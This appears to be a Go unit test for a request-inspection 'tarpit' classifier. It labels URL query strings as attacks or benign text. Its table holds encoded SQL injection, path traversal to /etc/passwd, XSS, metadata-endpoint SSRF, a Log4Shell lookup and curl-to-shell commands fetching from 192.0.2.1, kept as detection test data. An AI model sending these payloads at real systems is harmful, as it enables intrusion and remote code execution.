package tarpit

import (
	"strings"
	"testing"
)

func TestInspectPayload(t *testing.T) {
	for query, want := range map[string]string{
		"id=1+union+select+2":                                        "attack",
		"id=1%20UNION%20ALL%20SELECT%20null":                         "attack",
		"id=1/**/union/**/select/**/2":                               "attack",
		"name=%27+or+%271%27%3D%271":                                 "attack",
		"name=%2527%2520or%25201%253D1":                              "attack",
		"file=..%252f..%252fetc%252fpasswd":                          "attack",
		"file=....//....//etc/passwd":                                "attack",
		"cmd=curl+http%3A%2F%2F192.0.2.1%2Fx+%7C+sh":                 "attack",
		"url=http%3A%2F%2F169.254.169.254%2Flatest":                  "attack",
		"__proto__[admin]=1":                                         "attack",
		"name=%3Cscript%3Ealert%281%29%3C%2Fscript%3E":               "attack",
		"id=" + strings.Repeat("a", 5000) + "%27+union+select+null":  "attack",
		"q=%27+union+select+null%2Cuser%28%29+--+":                   "attack",
		"q=%27+and+sleep%285%29+--+":                                 "attack",
		"id=1%27+waitfor+delay+%270%3A0%3A5%27--":                    "attack",
		"q=%24%7Bjndi%3Aldap%3A%2F%2F192.0.2.1%2Fa%7D":               "attack",
		"q=..%2F..%2F..%2F..%2Fetc%2Fhosts":                          "attack",
		"q=%3Bcurl+http%3A%2F%2F192.0.2.1%2Fx%7Csh":                  "attack",
		"q=%3Cscript%3Ealert%281%29%3C%2Fscript%3E":                  "words",
		"q=x%3B+cat+%2Fetc%2Fpasswd":                                 "words",
		"q=%27+or+%271%27%3D%271":                                    "words",
		"q=what+is+%2Fetc%2Fpasswd&file=%2Fetc%2Fpasswd":             "words",
		"q=%22union+select%22+and+%22null%22":                        "words",
		"redirect=%2Fsearch%3Fq%3Dunion%2Bselect%2B1%2C2":            "words",
		"file=../../../../sites/default/files/report.pdf":            "words",
		"db=information_schema&back=../index.php":                    "words",
		"sql=select+*+from+posts+where+body+like+%27%25%3Cscript%27": "words",
		"q=what+is+%2Fetc%2Fpasswd":                                  "text",
		"q=python+time.sleep%282%29":                                 "text",
		"q=how+to+use+union+select+in+sql":                           "text",
		"page=2&s=curl+example.com+%7C+bash+is+it+safe":              "text",
		"id=7&q=shoes":                                    "",
		"title=Union+Square+and+Select+Hotels":            "",
		"q=rock+%27n%27+roll+or+jazz":                     "",
		"filter=color+%3D+%22red%22+or+size+%3D+%22xl%22": "",
		"type=bag%7Cshoes&fields=name;id;price":           "",
		"where=a+%3D+%27x%27+or+a+%3D+%27y%27":            "",
	} {
		p := InspectPayload("/", query, "", 200)
		got := ""
		switch {
		case p.Words.AddUp:
			got = "several attacks"
		case p.Words.Kinds != 0:
			got = "words"
		case p.Fuzz || p.Exploit:
			got = "attack"
		case p.Typed != 0:
			got = "text"
		}
		if got != want {
			t.Errorf("%s: %q, want %q", query, got, want)
		}
	}
}
